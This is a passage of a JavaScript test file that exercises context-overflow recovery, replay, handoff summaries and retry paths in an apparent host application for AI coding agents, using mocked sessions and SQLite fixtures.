      await draining;
    } else {
      release();
      await new Promise(resolve => setImmediate(resolve));
      await new Promise(resolve => setImmediate(resolve));
    }
    assert.equal(recovery.replayClientId('lifecycle'), undefined);
    release();
  });
}

async function chatThroughRecovery(t, overrides = {}) {
  const hub = createEventHub();
  const r = await assembledRecovery(t, { hub, ...overrides });
  const writes = [];
  const response = Object.assign(new EventEmitter(), {
    writableEnded: false, headersSent: false,
    writeHead(status) { this.statusCode = status; this.headersSent = true; },
    write(chunk) { writes.push(String(chunk)); },
    end(chunk) { if (chunk) writes.push(String(chunk)); this.writableEnded = true; this.emit('close'); },
  });
  const chat = createChatHandler({ events: hub, readSession: async id => ({ id, status: 'active' }),
    createSession: async () => { throw new Error('the task exists'); },
    enqueue: (id, input) => r.h.queue.enqueue(id, input), inputStatus: async () => 'running' });
  const send = async (id, clientId) => {
    await r.db.createTask(id);
    await chat(Readable.from([Buffer.from(JSON.stringify({ sessionId: id, clientId, prompt: 'long task' }))]), response);
    await waitFor(() => r.h.maker.sessions.get(id)?.sent.length === 1);
    const first = r.h.maker.sessions.get(id);
    first.emit({ type: 'error', data: OVERFLOW, sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId });
    return first;
  };
  const streamed = () => writes.join('').split('\n\n').filter(line => line.startsWith('data: '))
    .map(line => JSON.parse(line.slice('data: '.length)));
  return { ...r, response, writes, send, streamed };
}

test('context recovery through /api/chat: the stream carries the replay\'s answer and ends after its done, with one user row', { timeout: 30_000 }, async t => {
  const c = await chatThroughRecovery(t);
  const first = await c.send('chat-recovered', 'chat-input');
  await waitFor(() => { const next = c.h.maker.sessions.get('chat-recovered'); return next && next !== first && next.sent.length === 1; });
  const replayed = c.h.maker.sessions.get('chat-recovered');
  const stamp = { sessionTurnGeneration: replayed.generation, sessionInstanceId: replayed.instanceId };
  replayed.emit({ type: 'text', data: { text: 'replayed answer' }, ...stamp });
  await waitFor(() => c.streamed().some(event => event.event?.data?.text === 'replayed answer' || event.data?.text === 'replayed answer'));
  assert.equal(c.response.writableEnded, false, 'the stream is still open while the replay runs');
  replayed.emit({ type: 'done', data: {}, ...stamp });
  await waitFor(() => c.response.writableEnded);
  const answer = c.streamed().filter(event => event.inputClientId === 'chat-input' && event.type === 'text');
  assert.equal(answer.length, 1, 'the replay\'s answer is stamped with the replayed message\'s client id');
  assert.equal(c.streamed().filter(event => event.type === 'error').length, 0, 'the held overflow error is not shown');
  assert.match(c.writes.at(-1), /event: end/);
  assert.equal(c.rows('chat-recovered', 'user').length, 1, 'the replay writes no second user row');
  assert.deepEqual(c.rows('chat-recovered', 'user').map(row => row.client_id), ['chat-input']);
  await waitFor(() => !c.h.queue.projection('chat-recovered').turnInProgress);
});

test('context recovery through /api/chat: a stop during the replay ends the stream with the message\'s interrupted receipt', { timeout: 30_000 }, async t => {
  const c = await chatThroughRecovery(t);
  const first = await c.send('chat-stopped', 'chat-stop-input');
  await waitFor(() => { const next = c.h.maker.sessions.get('chat-stopped'); return next && next !== first && next.sent.length === 1; });
  assert.equal(c.response.writableEnded, false);
  await c.h.queue.stop('chat-stopped');
  await waitFor(() => c.response.writableEnded);
  assert.ok(c.streamed().some(event => event.type === 'input_receipt' && event.inputClientId === 'chat-stop-input'
    && event.status === 'interrupted'));
  assert.equal(c.rows('chat-stopped', 'user').length, 1);
});

test('context recovery through /api/chat: a recovery that fails shows the held error to the message\'s stream, which ends', { timeout: 30_000 }, async t => {
  const c = await chatThroughRecovery(t);
  const create = c.h.maker.createSession;
  let created = 0;
  c.h.maker.createSession = async opts => {
    const session = await create(opts);
    if (++created === 2) session.send = async () => { throw new Error('vendor failed'); };
    return session;
  };
  await c.send('chat-failed', 'chat-fail-input');
  await waitFor(() => c.response.writableEnded);
  const errors = c.streamed().filter(event => event.type === 'error');
  assert.equal(errors.length, 1);
  assert.equal(errors[0].inputClientId, 'chat-fail-input', 'the error carries the replayed message\'s client id');
  assert.equal(c.rows('chat-failed', 'user').length, 1);
});

test('context recovery assembly: a steer in flight when the replay is accepted is not aborted', { timeout: 30_000 }, async t => {
  const r = await assembledRecovery(t);
  let releaseReplay, releaseSteer, steering;
  const replayHeld = new Promise(resolve => { releaseReplay = resolve; });
  const steerHeld = new Promise(resolve => { releaseSteer = resolve; });
  const steerStarted = new Promise(resolve => { steering = resolve; });
  const create = r.h.maker.createSession.bind(r.h.maker);
  let created = 0;
  r.h.maker.createSession = async (...args) => {
    const session = await create(...args);
    if ((created += 1) === 2) {
      const send = session.send.bind(session);
      session.send = async (...sendArgs) => { const result = await send(...sendArgs); await replayHeld; return result; };
      const steer = session.steer.bind(session);
      session.steer = async (text, options = {}) => steer(text, { ...options,
        beforeProviderStart: async () => { steering(); await steerHeld; await options.beforeProviderStart?.(); } });
    }
    return session;
  };
  const first = await r.overflow('assembled-steer');
  await waitFor(() => created === 2 && r.h.maker.sessions.get('assembled-steer')?.sent.length === 1);
  const replayed = r.h.maker.sessions.get('assembled-steer');
  assert.notEqual(replayed, first);
  const steered = r.h.queue.steer('assembled-steer', { clientId: 'steer-during-replay', text: 'also this' });
  await steerStarted;
  releaseReplay();
  await waitFor(() => !r.h.queue.projection('assembled-steer').error);
  releaseSteer();
  assert.equal(await steered, true, 'the steer is accepted');
  assert.deepEqual(replayed.sent, [`${r.marker('assembled-steer').handoff}\n\nlong task`, 'steer:also this']);
});

for (const [failure, switchAfter] of [
  ['none', 0], ['reject', 0], ['throw', 0], ['reject', 1], ['throw', 2],
]) test(`context recovery assembly: account retry sends the failed input once after persistence (${failure}, switch after ${switchAfter})`, { timeout: 30_000 }, async t => {
  const r = await assembledRecovery(t, { isContextRecoveryOpen: () => false });
  const id = 'account-retry';
  const first = await r.overflow(id, 'retry this input');
  const { queue, maker } = r.h;
  await waitFor(() => queue.projection(id).recovery?.kind === 'active-turn');
  const switchAccount = async () => {
    const previous = queue.projection(id).recovery.item.clientId;
    await queue.contextRecoveryRollover().prepareNativeSessionRecovery(id, 'retain-route', () => {}, undefined,
      { accountSelection: true, replay: queue.accountSelectionReplay(id) });
    assert.equal(queue.projection(id).recovery?.item.clientId, previous);
    assert.match(await r.handoffs.peek(id), /retry this input/);
  };
  if (!switchAfter) await switchAccount();
  if (failure !== 'none') {
    const create = maker.createSession.bind(maker);
    let remaining = 2;
    const intercept = session => {
      const send = session.send.bind(session);
      session.send = async (message, options) => {
        if (!remaining) return send(message, options);
        remaining--;
        options.onTurnReserved?.(++session.generation);
        await options.beforeProviderStart?.();
        await options.onAccepted?.(options.signal);
        if (failure === 'throw') throw new Error('provider did not start');
        return { accepted: false, reason: 'cancelled-before-dispatch' };
      };
      return session;
    };
    if (switchAfter) intercept(first);
    maker.createSession = async opts => intercept(await create(opts));
    for (let i = 0; i < 2; i++) {
      const previous = queue.projection(id).recovery.item.clientId;
      await queue.retryLastError(id);
      await waitFor(() => queue.projection(id).recovery?.kind === 'active-turn'
        && queue.projection(id).recovery.item.clientId !== previous);
      assert.equal(r.rows(id, 'user').length, i + 2);
      if (i + 1 < switchAfter) continue;
      if (i + 1 === switchAfter) await switchAccount();
      assert.equal(r.marker(id).consumed, false);
      r.handoffs.clear(id);
      assert.match(await r.handoffs.peek(id, 'unrelated'), /retry this input/);
    }
  }
  await queue.retryLastError(id);
  await waitFor(() => maker.getSession(id) && maker.getSession(id) !== first && maker.getSession(id).sent.length);
  assert.equal(maker.getSession(id).sent.length, 1);
  assert.equal(maker.getSession(id).sent[0].split('retry this input').length, 2);
  await waitFor(() => r.marker(id).consumed);
  assert.equal(await r.handoffs.peek(id), null);
});

test('context recovery assembly: onRebuilt changes nothing once the runtime is closing, the task is closed or the owner changed', { timeout: 30_000 }, async t => {
  let owner = { id: 'owner-a' };
  const r = await assembledRecovery(t, { isContextRecoveryOpen: () => false, getOwner: () => owner });
  const failed = async id => {
    await r.overflow(id);
    await waitFor(() => Boolean(r.h.queue.projection(id).error));
  };
  const clear = id => r.runtimes.at(-1).coordinator.clearError(id);
  await failed('rebuilt-control');
  clear('rebuilt-control');
  assert.equal(r.h.queue.projection('rebuilt-control').error, null, 'otherwise it clears the error at once');

  await failed('rebuilt-closed');
  const closing = r.h.queue.disposeSession('rebuilt-closed');
  clear('rebuilt-closed');
  assert.match(r.h.queue.projection('rebuilt-closed').error, /prompt is too long/, 'a closed task keeps its state');
  await closing;

  await failed('rebuilt-owner');
  owner = { id: 'owner-b' };
  clear('rebuilt-owner');
  assert.match(r.h.queue.projection('rebuilt-owner').error, /prompt is too long/, 'a runtime whose owner changed keeps its state');

  const disposing = r.h.queue.dispose();
  clear('rebuilt-owner');
  owner = { id: 'owner-a' };
  clear('rebuilt-owner');
  assert.match(r.h.queue.projection('rebuilt-owner').error, /prompt is too long/, 'a closing runtime keeps its state');
  await assertOwnerChangedDisposal(disposing);
});

test('context recovery assembly: input queued while the replayed turn runs waits for it', { timeout: 30_000 }, async t => {
  const r = await assembledRecovery(t);
  const first = await r.overflow('assembled-next');
  await waitFor(() => { const next = r.h.maker.sessions.get('assembled-next'); return next && next !== first && next.sent.length === 1; });
  const replayed = r.h.maker.sessions.get('assembled-next');
  await waitFor(() => !r.h.queue.projection('assembled-next').error);
  await r.h.queue.enqueue('assembled-next', { clientId: 'after-replay', text: 'next' });
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  const replay = `${r.marker('assembled-next').handoff}\n\nlong task`;
  assert.deepEqual(replayed.sent, [replay], 'the queued input waits while the replay runs');
  replayed.emit({ type: 'done', data: {}, sessionTurnGeneration: replayed.generation, sessionInstanceId: replayed.instanceId });
  await waitFor(() => replayed.sent.length === 2);
  assert.deepEqual(replayed.sent, [replay, 'next'], 'the summary went with the replay only');
});

test('context recovery assembly: the coordinator holds an overflow error from its arrival until the rebuild clears it, with no error row', { timeout: 30_000 }, async t => {
  const r = await assembledRecovery(t);
  const id = 'assembled-handed';
  const first = await r.overflow(id);
  assert.ok(r.h.queue.projection(id).error, 'the coordinator has the error on arrival');
  await waitFor(() => { const next = r.h.maker.sessions.get(id); return next && next !== first && next.sent.length === 1; });
  await waitFor(() => !r.h.queue.projection(id).error);
  assert.deepEqual(r.rows(id, 'error'), []);
});

async function preSendRecovery(t, agent = 'codex', overrides = {}) {
  const db = await recoveryDatabase(t);
  const home = path.join(db.root, 'home');
  mkdirSync(home);
  const keys = ['HOME', 'USERPROFILE', 'CODEX_HOME', 'APPDATA', 'XDG_CONFIG_HOME'];
  const before = Object.fromEntries(keys.map(key => [key, process.env[key]]));
  Object.assign(process.env, { HOME: home, USERPROFILE: home, APPDATA: home, XDG_CONFIG_HOME: home });
  delete process.env.CODEX_HOME;
  t.after(() => {
    for (const key of keys) {
      if (before[key] === undefined) delete process.env[key];
      else process.env[key] = before[key];
    }
  });
  const id = 'pre-send-task';
  const thread = '04111111-2222-4333-8444-555555555551';
  const profile = path.join(db.root, 'profile');
  const codexHistory = createHostCodexThreadStorage({
    profileDir: profile, accounts: { codexAccountHome: key => path.join(profile, 'codex-accounts', key) },
    check: () => {},
  });
  const lookup = t.mock.method(codexHistory, 'readCodexThreadStorageReadOnly');
  let h;
  const pendingHandoff = createHostAgentHandoffPending({ getOwner: getCurrentDbClientSnapshot,
    publish: event => h.events.push(event), log: quiet });
  h = createHarness({
    ...createHostContextRecoveryWiring({
      openKinds: new Set(['context-overflow']), pendingHandoff,
      getGraph: () => ({ maker: h.maker, contextRecovery: { codexHistory, resolveVerifiedWindow: () => null, resolveHandoffWindow: () => null } }),
      persistMessage: (...args) => db.persistMessage(...args), publish: event => h.events.push(event), log: quiet,
    }),
    getOwner: getCurrentDbClientSnapshot, pendingHandoff, persistMessage: db.persistMessage,
    ...overrides,
    readSession: async () => {
      const row = db.db.prepare('SELECT sdk_session_id FROM sessions WHERE id = ?').get(id);
      return { id, agentKind: agent, status: 'active', model: 'stored-model', providerId: 'xd',
        permissionMode: 'ask', workingDir: db.root, sdkSessionId: row.sdk_session_id };
    },
  });
  const originalOwner = getCurrentDbClientSnapshot();
  t.after(async () => {
    if (getCurrentDbClientSnapshot() === originalOwner) await h.queue.dispose();
    else await assertOwnerChangedDisposal(h.queue.dispose());
  });
  await db.createTask(id);
  db.db.prepare('UPDATE sessions SET agent_kind = ? WHERE id = ?').run(agent === 'claude-code' ? 'cc' : agent, id);
  const send = text => h.queue.enqueue(id, { clientId: text, text });
  await send('first');
  await waitFor(() => h.maker.getSession(id)?.sent.length === 1);
  const first = h.maker.getSession(id);
  function done(session) {
    session.emit({ type: 'done', data: {}, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
    return waitFor(() => !h.queue.projection(id).running);
  }
  await done(first);
  await db.persistMessage(id, { role: 'assistant', clientId: 'first-reply', content: 'previous answer to retain' });
  db.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run(thread, id);
  const close = t.mock.method(h.maker, 'closeSession');
  const markers = () => db.db.prepare("SELECT content FROM messages WHERE session_id = ? AND role = 'context_rebuild'").all(id);
  const seedError = () => db.persistMessage(id, { clientId: 'old-error', role: 'error', content: { reason: CODEX_HISTORY_OVERSIZED_REASON } });
  function writeRollout(folder, oversized = false) {
    const dir = path.join(folder, 'sessions', '2026', '11', '18');
    mkdirSync(dir, { recursive: true });
    const meta = { type: 'session_meta', timestamp: '2026-11-18T00:00:00Z', payload: { id: thread, source: 'cli', cwd: home } };
    const lines = [JSON.stringify(meta)];
    if (oversized) lines.push(JSON.stringify({ payload: { type: 'custom_tool_call_output',
      output: 'data:image/png;base64,' + 'A'.repeat(CODEX_LIVE_TAIL_OVERSIZED_BYTES) } }));
    writeFileSync(path.join(dir, 'rollout-2026-11-18T00-00-00-' + thread + '.jsonl'), lines.join('\n') + '\n');
  }
  return { db, h, id, first, home, profile, close, lookup, send, done, markers, seedError, writeRollout, pendingHandoff };
}

for (const [scenario, rebuild] of [
  ['healthy Host history', false], ['healthy history only in the external Codex home', false],
  ['oversized Host history', true], ['missing history', true], ['a task now using another engine', true],
]) {
  test('pre-send recovery: ' + scenario, async t => {
    const codex = scenario !== 'a task now using another engine';
    const r = await preSendRecovery(lifoCleanup(t), codex ? 'codex' : 'claude-code');
    if (scenario !== 'missing history') {
      const external = scenario === 'healthy history only in the external Codex home';
      r.writeRollout(external ? path.join(r.home, '.codex') : path.join(r.profile, 'codex-home'), scenario === 'oversized Host history');
    }
    await r.seedError();
    await r.send('next');
    await waitFor(() => r.h.maker.getSession(r.id)?.sent.some(text => text.endsWith('next')));
    const live = r.h.maker.getSession(r.id);
    assert.equal(r.lookup.mock.callCount(), codex ? 1 : 0);
    assert.equal(r.close.mock.callCount(), rebuild ? 1 : 0);
    assert.equal(r.markers().length, rebuild ? 1 : 0);
    if (!rebuild) {
      assert.equal(live, r.first);
      assert.deepEqual(live.sent, ['first', 'next']);
      return;
    }
    assert.notEqual(live, r.first);
    assert.equal(live.options.resumeSessionId, undefined);
    const handoff = JSON.parse(r.markers()[0].content).handoff;
    assert.match(handoff, /previous answer to retain/);
    assert.deepEqual(live.sent, [handoff + '\n\nnext']);
    await r.done(live);
    await r.send('again');
    await waitFor(() => live.sent.length === 2);
    assert.equal(live.sent[1], 'again');
    assert.equal(r.markers().length, 1);
  });
}

for (const requestedPlan of [true, false]) {
  test(`Claude invalid-image retry retains a zero-progress Plan request: ${requestedPlan}`, async t => {
    t = lifoCleanup(t);
    let planModeEnabled = requestedPlan;
    const h = createHarness({
      hasAssistantProgressAfter: async () => false,
      readSession: async id => ({ id, status: 'active', agentKind: 'claude-code', model: 'fixture-model',
        workingDir: os.tmpdir(), permissionMode: 'bypassPermissions', planModeEnabled }),
    });
    t.after(() => h.queue.dispose());
    await enqueue(h, 'media-plan', { clientId: 'first', text: 'Plan this request before editing' });
    const session = h.maker.getSession('media-plan');
    assert.equal(session.sendOptions[0].planMode, requestedPlan);
    planModeEnabled = false;
    session.emit({ type: 'error', data: {
      message: 'API Error: 400 The image data you provided does not represent a valid image.',
    }, sessionTurnGeneration: session.generation });
    await waitFor(() => Boolean(h.queue.projection('media-plan').error));
    await h.queue.retryLastError('media-plan');
    await waitFor(() => session.sendOptions.length === 2);
    assert.equal(session.sendOptions[1].planMode, requestedPlan);
    assert.equal(session.options.permissionMode, 'bypassPermissions');
  });
}

async function acpMediaFailure(t, progress) {
  const r = await preSendRecovery(lifoCleanup(t), 'acp', {
    hasAssistantProgressAfter: hasAssistantProgressAfterMessage, getRecoveryContextSnapshot,
  });
  await r.h.queue.enqueue(r.id, { clientId: 'desktop-request', text: 'finish report' }, undefined, { [DEVICE_INPUT_ORIGIN]: 'local' });
  await waitFor(() => r.first.sent.length === 2);
  if (progress) await r.db.persistMessage(r.id, { role: 'assistant', clientId: 'progress', content: 'export complete' });
  const media = { output: [{ type: 'image', data: 'broken-image-bytes' }] };
  await r.db.persistMessage(r.id, { role: 'tool_result', clientId: 'preview', content: media });
  const oldId = r.db.db.prepare('SELECT sdk_session_id FROM sessions WHERE id = ?').get(r.id).sdk_session_id;
  assert.ok(oldId);
  const error = {
    message: 'ACP session/prompt failed (-32603): INVALID_ARGUMENT (code 400): Unable to process input: the file or media data is empty, corrupted, or malformed.',
    reason: 'acp-request-failed', errorStatus: 400, isTerminal: true,
  };
  r.first.emit({ type: 'error', data: error, sessionTurnGeneration: r.first.generation, sessionInstanceId: r.first.instanceId });
  await waitFor(() => Boolean(r.h.queue.projection(r.id).error) && r.db.errorRows(r.id).length === 1);
  return { r, oldId, error, media };
}

for (const progress of [false, true]) {
  test(`pre-send recovery: ACP phone retry of a local input keeps the native session (progress=${progress})`, async t => {
    const { r, oldId } = await acpMediaFailure(t, progress);
    await runDeviceLinkInvokeContext({ controllerDeviceId: 'phone', controllerPlatform: 'ios', channel: 'maker:input:retry-last-error' },
      () => r.h.queue.retryLastError(r.id));
    await waitFor(() => r.h.maker.getSession(r.id)?.sent.length === 1);
    assert.equal(r.h.maker.getSession(r.id).options.resumeSessionId, oldId);
    assert.equal(r.markers().length, 0);
  });
}

for (const action of ['retry', 'retry with progress', 'continue', 'follow-up']) {
  test(`pre-send recovery: ACP ${action} leaves unreadable tool media in the old native session`, async t => {
    const { r, oldId, error, media } = await acpMediaFailure(t, action === 'retry with progress');
    const history = new Map([[oldId, [media]]]);
    const create = r.h.maker.createSession.bind(r.h.maker);
    const rejected = [];
    r.h.maker.createSession = async opts => {
      const session = await create(opts);
      if (history.get(opts.resumeSessionId)?.includes(media)) {
        session.send = async () => {
          rejected.push(opts.resumeSessionId);
          throw new Error(error.message);
        };
      }
      return session;
    };
    if (action === 'retry' || action === 'retry with progress') await r.h.queue.retryLastError(r.id);
    else {
      if (action === 'continue') await r.h.maker.closeSession(r.id, 'runtime-refresh');
      const text = action === 'continue' ? CONTINUE_AFTER_ERROR_PROMPT : 'next step';
      await r.h.queue.enqueue(r.id, { clientId: 'next', text }, undefined, { [DEVICE_INPUT_ORIGIN]: 'local' });
    }
    await waitFor(() => rejected.length || r.h.maker.getSession(r.id)?.sent.length === 1);
    assert.deepEqual(rejected, []);
    const fresh = r.h.maker.getSession(r.id);
    assert.notEqual(fresh, r.first);
    assert.equal(fresh.options.resumeSessionId, undefined);
    assert.equal(r.markers().length, 1);
    assert.match(fresh.sent[0], /previous answer to retain/);
    if (action === 'retry with progress') {
      assert.match(fresh.sent[0], /export complete/);
      assert.ok(fresh.sent[0].includes(CONTINUE_AFTER_ERROR_PROMPT));
    }
    if (action === 'follow-up') assert.ok(fresh.sent[0].endsWith('next step'));
    assert.equal(fresh.sent[0].split('finish report').length - 1, 1);
    assert.doesNotMatch(fresh.sent[0], /broken-image-bytes|INVALID_ARGUMENT/);
    assert.equal(r.db.errorRows(r.id).length, 1);
    await r.done(fresh);
    await r.send('again');
    await waitFor(() => fresh.sent.length === 2);
    assert.equal(fresh.sent[1], 'again');
    assert.equal(r.markers().length, 1);
  });
}

test('pre-send recovery: background preparation does not recover Claude invalid-image history', async t => {
  const r = await preSendRecovery(lifoCleanup(t), 'claude-code');
  await r.db.persistMessage(r.id, { clientId: 'media-error', role: 'error', content: {
    message: 'API Error: 400 The image data you provided does not represent a valid image.',
  } });
  assert.equal(await r.h.queue.contextRecoveryRollover().prepareUnhealthySession(r.id), false);
  assert.equal(r.close.mock.callCount(), 0);
  assert.equal(r.markers().length, 0);
  assert.deepEqual(r.first.sent, ['first']);
});

test('pre-send recovery: Claude invalid-image history rebuilds only on user input and retains completed work', async t => {
  const r = await preSendRecovery(lifoCleanup(t), 'claude-code');
  const error = 'API Error: 400 The image data you provided does not represent a valid image.';
  await r.db.persistMessage(r.id, { clientId: 'media-error', role: 'error', content: { message: error } });
  assert.equal(r.close.mock.callCount(), 0);
  assert.equal(r.markers().length, 0);
  await r.send('next');
  await waitFor(() => r.h.maker.getSession(r.id)?.sent.some(text => text.endsWith('next')));
  const live = r.h.maker.getSession(r.id);
  assert.notEqual(live, r.first);
  assert.equal(live.options.resumeSessionId, undefined);
  assert.equal(r.markers().length, 1);
  const handoff = JSON.parse(r.markers()[0].content).handoff;
  assert.match(handoff, /\[Image recovery\]/);
  assert.match(handoff, /first/);
  assert.match(handoff, /previous answer to retain/);
  assert.equal(r.db.errorRows(r.id).length, 1);
  await r.done(live);
  r.db.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run('healthy-after-media-recovery', r.id);
  await r.send('again');
  await waitFor(() => live.sent.length === 2);
  assert.equal(live.sent[1], 'again');
  assert.equal(r.markers().length, 1);
});

test('pre-send recovery: Claude media recovery cannot replace a concurrently changed native session', async t => {
  const r = await preSendRecovery(lifoCleanup(t), 'claude-code');
  await r.db.persistMessage(r.id, { clientId: 'media-error', role: 'error', content: {
    message: 'API Error: 400 The image data you provided does not represent a valid image.',
  } });
  const close = r.h.maker.closeSession.bind(r.h.maker);
  r.h.maker.closeSession = async (...args) => {
    await close(...args);
    r.db.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run('newer-native', r.id);
  };
  await r.send('next');
  await waitFor(() => Boolean(r.h.queue.projection(r.id).error));
  assert.deepEqual(r.first.sent, ['first']);
  assert.equal(r.markers().length, 0);
  assert.equal(await r.pendingHandoff.peek(r.id), null);
  assert.equal(r.db.db.prepare('SELECT sdk_session_id AS id FROM sessions WHERE id = ?').get(r.id).id, 'newer-native');
});

test('pre-send recovery: a live oversized-history error stays on the ordinary terminal path', async t => {
  const r = await preSendRecovery(lifoCleanup(t));
  await r.send('second');
  await waitFor(() => r.first.sent.length === 2);
  r.first.emit({ type: 'error', data: { reason: CODEX_HISTORY_OVERSIZED_REASON, message: 'old history limit' },
    sessionTurnGeneration: r.first.generation, sessionInstanceId: r.first.instanceId });
  await waitFor(() => r.db.errorRows(r.id).length === 1 && r.h.queue.projection(r.id).error);
  assert.equal(r.h.events.filter(event => event.type === 'error' && event.sessionId === r.id).length, 1);
  assert.equal(r.lookup.mock.callCount(), 0);
  assert.equal(r.close.mock.callCount(), 0);
  assert.equal(r.markers().length, 0);
});

test('pre-send recovery: a rebuild write failure refuses the input before dispatch', async t => {
  const r = await preSendRecovery(lifoCleanup(t));
  await r.seedError();
  r.db.db.exec("CREATE TRIGGER reject_rebuild BEFORE INSERT ON messages WHEN NEW.role = 'context_rebuild' BEGIN SELECT RAISE(ABORT, 'fixture rebuild failed'); END");
  await r.send('next');
  await waitFor(() => Boolean(r.h.queue.projection(r.id).error));
  assert.match(r.h.queue.projection(r.id).error, /fixture rebuild failed/);
  assert.deepEqual(r.first.sent, ['first']);
  assert.equal(r.h.maker.getSession(r.id), null);
  assert.equal(r.markers().length, 0);
});

for (const boundary of ['before close', 'before commit', 'before handoff']) {
  test('pre-send recovery: an owner change ' + boundary + ' protects the new account', async t => {
    t = lifoCleanup(t);
    const other = await recoveryDatabase(t);
    const otherClient = getCurrentDbClientSnapshot().client;
    const r = await preSendRecovery(t, 'claude-code');
    await other.createTask(r.id);
    other.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run('other-thread', r.id);
    await r.seedError();
    const switchOwner = () => setCurrentDbClient(otherClient, 'other-account');
    if (boundary === 'before close') {
      r.first.getUsageSnapshot = () => { switchOwner(); return { contextTokens: 0, contextWindow: 100 }; };
    } else if (boundary === 'before commit') {
      const close = r.h.maker.closeSession.bind(r.h.maker);
      r.h.maker.closeSession = async (...args) => { await close(...args); switchOwner(); };
    } else {
      const persist = r.db.persistMessage;
      t.mock.method(r.db, 'persistMessage', async (...args) => { await persist(...args); switchOwner(); });
    }
    await assert.rejects(r.h.queue.contextRecoveryRollover().prepareUnhealthySession(r.id), /owner changed/);
    assert.equal(r.close.mock.callCount(), boundary === 'before close' ? 0 : 1);
    assert.equal(other.db.prepare('SELECT sdk_session_id AS thread FROM sessions WHERE id = ?').get(r.id).thread, 'other-thread');
    assert.equal(other.db.prepare("SELECT count(*) AS count FROM messages WHERE role = 'context_rebuild'").get().count, 0);
    assert.equal(r.markers().length, boundary === 'before handoff' ? 1 : 0);
    assert.equal(await r.pendingHandoff.peek(r.id), null);
  });
}

test('pre-send recovery: a healthy decision cannot reuse the next owner\'s live session', async t => {
  t = lifoCleanup(t);
  const other = await recoveryDatabase(t);
  const otherClient = getCurrentDbClientSnapshot().client;
  const r = await preSendRecovery(t, 'claude-code');
  let changed = false;
  r.first.getUsageSnapshot = () => {
    setCurrentDbClient(otherClient, 'other-account');
    changed = true;
    return { contextTokens: 1, contextWindow: 100 };
  };
  const getStatus = t.mock.fn(() => 'idle');
  r.first.getStatus = () => changed ? getStatus() : 'idle';
  await r.send('next');
  await waitFor(() => changed && Boolean(r.h.queue.projection(r.id).error));
  assert.equal(getStatus.mock.callCount(), 0, 'the old send never inspects the replacement owner\'s live session');
  assert.deepEqual(r.first.sent, ['first']);
});

test('Pi request body rejection after image tools hands off text once on the next ordinary input', async t => {
  t = lifoCleanup(t);
  const db = await recoveryDatabase(t);
  const id = 'pi-body-limit';
  await db.createTask(id);
  db.db.prepare("UPDATE sessions SET agent_kind = 'pi' WHERE id = ?").run(id);
  const { h } = assembledRuntime(t, db, {
    readSession: async id => ({ id, status: 'active', agentKind: 'pi', model: 'stored-model',
      workingDir: db.root, providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }),
  });
  await h.queue.enqueue(id, { clientId: 'original', text: 'Compare the diagrams' });
  await waitFor(() => h.maker.getSession(id)?.sent.length === 1);
  const first = h.maker.getSession(id);
  db.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run('old-pi', id);
  first.getUsageSnapshot = () => ({ contextTokens: 15_600, contextWindow: 100_000 });
  const ctx = createPiTranslateContext(quiet);
  const sink = { push: event => first.emit({ ...event, sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId }) };
  const tool = { toolCallId: 'read-diagram', toolName: 'read' };
  const data = Buffer.from('old-image-payload'.repeat(512)).toString('base64');
  const sdkError = '413 {"error":{"type":"request_too_large","message":"Upstream rejected this request as too large."}}';
  for (const event of [
    { type: 'agent_start' },
    { type: 'message_end', message: { role: 'assistant', stopReason: 'toolUse', content: [{ type: 'text', text: 'First diagram checked' }] } },
    { type: 'tool_execution_start', ...tool, args: { path: 'diagram.png' } },
    { type: 'tool_execution_end', ...tool, result: { content: [{ type: 'image', mimeType: 'image/png', data }] } },
    { type: 'compaction_start', reason: 'threshold' },
    { type: 'compaction_end', reason: 'threshold', result: { tokensBefore: 30_000, estimatedTokensAfter: 15_600 } },
    { type: 'message_end', message: { role: 'assistant', stopReason: 'error', content: [], errorMessage: sdkError } },
    { type: 'agent_end' }, { type: 'agent_settled' },
  ]) translatePiEvent(event, sink, ctx);
  const rows = role => db.db.prepare('SELECT content FROM messages WHERE session_id = ? AND role = ?').all(id, role);
  await waitFor(() => rows('error').length === 1 && !h.queue.projection(id).turnInProgress);
  assert.equal(JSON.parse(rows('error')[0].content).sdkError, sdkError);
  assert.equal(rows('tool_result').length, 1);
  assert.equal(rows('context_rebuild').length, 0);
  await h.queue.enqueue(id, { clientId: 'follow-up', text: 'Summarize now' });
  await waitFor(() => h.maker.getSession(id)?.sent.some(text => text.endsWith('Summarize now')));
  const live = h.maker.getSession(id);
  assert.equal(rows('context_rebuild').length, 1);
  assert.notEqual(live, first);
  assert.equal(db.db.prepare('SELECT sdk_session_id FROM sessions WHERE id = ?').get(id).sdk_session_id, null);
  assert.deepEqual(first.sent, ['Compare the diagrams']);
  assert.equal(live.sent.length, 1);
  assert.equal(live.sent[0].split('Compare the diagrams').length, 2);
  assert.match(live.sent[0], /First diagram checked/);
  assert.equal(live.sent[0].split('Summarize now').length, 2);
  assert.ok(!live.sent[0].includes(data.slice(0, 64)));
  assert.equal(rows('user').length, 2);
});

for (const full of [false, true]) {
  test('queued overflow gives way without replay or error: ' + (full ? 'full window rebuilds before dispatch' : 'healthy window keeps the runtime'), async t => {
    const r = await assembledRecovery(lifoCleanup(t));
    const id = 'assembled-queued-behind';
    await r.db.createTask(id);
    await r.h.queue.enqueue(id, { clientId: 'original', text: 'long task' });
    await waitFor(() => r.h.maker.getSession(id)?.sent.length === 1);
    const first = r.h.maker.getSession(id);
    r.db.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run('native-before-overflow', id);
    first.getUsageSnapshot = () => ({ contextTokens: full ? 200_000 : 25_000, contextWindow: 200_000 });
    await r.h.queue.enqueue(id, { clientId: 'queued-behind', text: 'next' });
    first.emit({ type: 'error', data: OVERFLOW, sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId });
    await waitFor(() => r.h.maker.getSession(id)?.sent.some(text => text.endsWith('next')));
    const live = r.h.maker.getSession(id);
    assert.equal(first === live, !full);
    assert.deepEqual(first.sent, full ? ['long task'] : ['long task', 'next']);
    assert.equal(r.rows(id, 'context_rebuild').length, full ? 1 : 0);
